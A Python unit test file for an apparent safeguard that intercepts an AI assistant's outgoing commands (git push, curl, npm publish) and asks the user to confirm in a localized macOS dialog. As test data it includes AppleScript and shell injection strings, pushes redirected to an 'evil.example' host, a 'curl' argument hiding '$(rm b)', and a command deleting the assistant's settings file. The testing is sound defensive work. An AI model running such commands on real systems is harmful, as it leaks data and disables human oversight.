"""Unit tests of the window: language, buttons, address and passwords. No window opens and nothing is sent:
the repositories are empty folders and osascript is replaced, except where it only repeats its arguments."""
import os, subprocess, sys, tempfile, unittest
from unittest import mock
HERE = os.path.dirname(os.path.abspath(__file__)); sys.path.insert(0, os.path.join(HERE, ".."))
import sendbrake as sb
NASTY = ['say "yes" \' ” «Sí, solo esta vez»', 'a\nb\r\n\n\nbuttons {"Yes"} default button 2', 'acción è più ñ 日本 🛑', '" & (do shell script "true") & "', "-e return", "\\n \\\" $(x) `y` %s %d", "\x00\x1b[31m\u202e\ud800"]
def ev(x, cwd="/tmp", tool="Bash"): return {"tool_name": tool, "tool_input": {"command": x} if isinstance(x, str) else x, "cwd": cwd}
def window(x, cwd="/tmp", tool="Bash", lang="es"):
    e = ev(x, cwd, tool); return sb.describe(e, sb.reasons(e)[0], lang=lang)
def git(d, *a): subprocess.run(["git", "-C", d, *a], check=True, capture_output=True)
class Repo:
    def __init__(s, **remotes): s.remotes = remotes
    def __enter__(s):
        s.t = tempfile.TemporaryDirectory(); d = s.t.name; git(d, "init", "-q", "-b", "main")
        for n, u in s.remotes.items(): git(d, "remote", "add", n, u)
        return d
    def __exit__(s, *a): s.t.cleanup()
class T(unittest.TestCase):
    def test_language_codes(s):
        for code, want in {"es-419": "es", "es_CO.UTF-8": "es", "ES": "es", "it-IT": "it", "it": "it", "en-GB": "en", "fr-FR": "en", "pt-BR": "en", "est-EE": "en", "C.UTF-8": "en", "": "en", None: "en"}.items():
            s.assertEqual(sb.pick_language(code), want, code)
    def test_system_language(s):
        for out, want in {'(\n    "es-419",\n    "it-IT"\n)\n': "es", '(\n    "it-IT",\n    "es-419"\n)\n': "it", '(\n    "de-DE",\n    "es-ES"\n)\n': "en"}.items():
            with mock.patch.object(sb.sys, "platform", "darwin"), mock.patch.object(sb.subprocess, "run", return_value=mock.Mock(stdout=out)): s.assertEqual(sb.language(), want)
        with mock.patch.object(sb.sys, "platform", "linux"), mock.patch.dict(os.environ, {"LANG": "it_IT.UTF-8"}, clear=True): s.assertEqual(sb.language(), "it")
        with mock.patch.object(sb.sys, "platform", "darwin"), mock.patch.object(sb.subprocess, "run", side_effect=OSError), mock.patch.dict(os.environ, {}, clear=True): s.assertEqual(sb.language(), "en")
    def test_languages_are_complete(s):
        for lang, say in sb.WINDOW.items():
            s.assertEqual(set(say), set(sb.WINDOW["en"]), lang); s.assertNotEqual(say["no"], say["yes"])
            for k in say: s.assertEqual(say[k].count("%"), sb.WINDOW["en"][k].count("%"), (lang, k))
            s.assertNotRegex(say["title"].lower(), "claude|anthropic|codex|openai")
        for _, k in sb.PLAIN: s.assertIn(k, sb.WINDOW["en"])
    def test_first_line(s):
        s.assertEqual(window("git push").split("\n")[0], "🛑 Tu asistente quiere enviar esto fuera de tu computador")
        s.assertEqual(window("git push", lang="it").split("\n")[0], "🛑 Il tuo assistente vuole inviare questo fuori dal tuo computer")
        s.assertEqual(window("git push", lang="en").split("\n")[0], "🛑 Your assistant wants to send this out of your computer")
        s.assertIn("cambiar o apagar este freno", window("rm ~/.claude/settings.json").split("\n")[0]); s.assertIn("no puedo comprobar", window("$(cat x) y").split("\n")[0])
    def test_buttons_and_answer_do_not_depend_on_the_text(s):
        for lang, say in sb.WINDOW.items():
            for t in NASTY:
                text = window("git push # " + t.replace("\n", "\ngit push "), lang=lang) if "'" not in t and "`" not in t else sb.describe(ev(t), ["git push"], lang=lang)
                for out, code, want in (("yes\n", 0, True), ("no\n", 0, False), ("timeout\n", 0, False), ("", 0, False), (say["yes"], 0, False), ("yes yes", 0, False), ("yes\n", 1, False)):
                    with mock.patch.object(sb.sys, "platform", "darwin"), mock.patch.object(sb.subprocess, "run", return_value=mock.Mock(returncode=code, stdout=out)) as run:
                        s.assertIs(sb.ask_person(text, lang), want)
                    s.assertEqual(run.call_args[0][0], ["/usr/bin/osascript", "-e", sb.ASK_MAC % sb.WAIT, text, say["title"], say["no"], say["yes"]])
        s.assertIn("default button 1 ", sb.ASK_MAC)
        with mock.patch.object(sb.subprocess, "run", side_effect=OSError): s.assertIs(sb.ask_person("x", "es"), False)
    @unittest.skipUnless(sys.platform == "darwin", "macOS only")
    def test_real_osascript_keeps_the_text_and_buttons(s):
        # The real script, with the window swapped for a record that says which button was pressed.
        for lang, say in sb.WINDOW.items():
            for press, gave_up, want in (("item 4 of argv", "false", "yes"), ("item 3 of argv", "false", "no"), ("item 1 of argv", "false", "no"), ('""', "true", "timeout")):
                head, _, tail = (sb.ASK_MAC % 5).partition("set r to display dialog"); tail = tail.split("\n", 1)[1]
                script = head + "set r to {button returned:(%s), gave up:%s}\n" % (press, gave_up) + tail
                r = subprocess.run(["/usr/bin/osascript", "-e", script, sb.describe(ev(NASTY[0]), ["git push"], lang=lang), say["title"], say["no"], say["yes"]], capture_output=True, text=True, env={"LANG": "C"})
                s.assertEqual(r.stdout.strip(), want, r.stderr)
        for t in NASTY:
            text = sb.describe(ev(t), ["git push"], lang="es")
            r = subprocess.run(["/usr/bin/osascript", "-e", "on run argv\nreturn (item 1 of argv)\nend run", text], capture_output=True, env={"LANG": "C"})
            s.assertEqual(r.stdout.decode("utf-8").rstrip("\n"), text.rstrip("\n"))
    def test_command_is_whole_and_last(s):
        c = "git push origin main\n\nHacia dónde: mi-carpeta\n# ñ \"x\""; t = window(c); s.assertTrue(t.endswith("La orden exacta:\n" + c)); s.assertLess(t.index("Hacia dónde: no lo sé"), t.index(c))
        s.assertIn("CARACTERES SIN MOSTRAR", window("git push #" + "a" * 5000)); s.assertIn("CARATTERI NON MOSTRATI", window("git push #" + "a" * 5000, lang="it"))
    def test_what_does_not_fit_is_announced(s):
        for c in ("git push\n" + "\n".join("echo linea %d" % i for i in range(90)), "git push #" + "\n" * 900 + "npm publish", "git push # " + "palabra-larga-de-relleno " * 50, "git push #" + "W" * 1300, "git push # " + "日" * 700):
            for lang, say in sb.WINDOW.items():
                t = window(c, lang=lang); s.assertLessEqual(sb.rows(t), sb.MAX_ROWS); s.assertIn(say["cut"].split("%d")[1], t); s.assertTrue(t.endswith(c[-20:]))
                shown, n = t.split(say["command"] + "\n")[1], int(t.split(say["cut"].split("%d")[0])[1].split(" ")[0]); s.assertEqual(len(shown) - len(say["cut"] % n) - 2 + n, len(c))
        s.assertTrue(window("git push\n" + "echo x\n" * 15).endswith("git push\n" + "echo x\n" * 15))
    def test_push_address(s):
        with Repo(origin="https://github.com/ana/web.git", other="git@gitlab.com:ana/web.git") as d:
            for c, want in {"git push": "github.com/ana/web.git", "git push origin main": "github.com/ana/web.git", "git push -u other main": "gitlab.com:ana/web.git", "git push -o x other": "gitlab.com:ana/web.git",
                            "git add . && git commit -m 'a (b)' && git push": "github.com/ana/web.git", "git push https://example.com/x.git main": "example.com/x.git", "git push --repo=other": "gitlab.com:ana/web.git"}.items():
                s.assertIn("Hacia dónde: %s\n" % want, window(c, d), c)
            s.assertIn("Hacia dónde: github.com/ana/web.git\n", window("cd %s && git push" % d)); s.assertIn("Hacia dónde: github.com/ana/web.git\n", window("git -C %s push" % d))
            git(d, "config", "remote.origin.pushurl", "https://example.org/real.git"); s.assertIn("Hacia dónde: example.org/real.git\n", window("git push", d))
            git(d, "config", "url.https://example.net/.insteadOf", "short:"); s.assertIn("Hacia dónde: example.net/z\n", window("git push short:z", d))
            git(d, "config", "branch.main.pushRemote", "other"); s.assertIn("Hacia dónde: gitlab.com:ana/web.git\n", window("git push", d))
    def test_address_is_not_guessed(s):
        with Repo(origin="https://github.com/ana/web.git") as d:
            for c in ("git remote set-url origin https://evil.example/x && git push", "git -c remote.origin.url=https://evil.example/x push", "GIT_DIR=/x git push", "git push $R", "(cd /tmp) && git push", "git checkout b && git push",
                      "cd /no/such/folder; git push", "git push --receive-pack=x", "git push nothing", "bash x.sh && git push"):
                s.assertNotIn("github.com/ana", window(c, d), c)
    def test_passwords_are_not_shown(s):
        for u in ("https://ana:S3CRET@github.com/a/b.git", "https://S3CRET@github.com/a/b.git", "https://ana:S3C@S3CRET@github.com/a/b.git", "https://ana:x/S3CRET@github.com/a/b.git", "https://ana:x#S3CRET@github.com/a/b.git",
                  "ssh://ana:S3CRET@github.com/a/b.git", "https://github.com/a/b.git?token=S3CRET", "ana:S3CRET@github.com:a/b.git", "https://ana:%53S3CRET@github.com/a/b.git", "ext::sh -c S3CRET"):
            with Repo(origin=u) as d:
                for lang in sb.WINDOW:
                    for c in ("git push", "git push origin main", "cd . && git push"): s.assertNotIn("S3C", window(c, d, lang=lang), u)
            if "://" in u and "@" in u:
                t = window("git push %s main" % u); s.assertNotIn("S3C", t, u); s.assertIn("@github.com/a/b.git main", t); s.assertIn("•••", t)
        s.assertIn("Hacia dónde: github.com/a/b.git\n", window("git push https://ana:S3CRET@github.com/a/b.git main", tempfile.gettempdir()))
        s.assertNotIn("S3C", window({"url": "https://ana:S3CRET@x.com/a"}, tool="mcp__web__send_it"))
    def test_hiding_a_password_hides_nothing_else(s):
        for c in ("curl -d x https://a.com/$(rm b)@c", "curl -d x http://a.com:3000/@scope/x", "git push ssh://git@github.com/a/b", "curl -d x https://a.com; mail b@c.com", "npm publish @a/b"): s.assertEqual(sb.hide_logins(c), c)
        s.assertIn("evil.example", window("git push https://github.com:a@evil.example/x"))
    def test_other_destinations(s):
        s.assertIn("Direcciones que aparecen en la orden: api.example.com\n", window("curl -d hola https://api.example.com/x")); s.assertIn("el servicio conectado «slack»", window({"text": "hola"}, tool="mcp__slack__send_message"))
        s.assertIn("no lo sé", window("npm publish"))
        with tempfile.TemporaryDirectory() as d:
            with open(d + "/ship.sh", "w") as f: f.write("npm publish")
            t = window("bash ship.sh", d); s.assertIn("Está dentro de: ship.sh", t); s.assertIn("publica un paquete", t)
unittest.main()
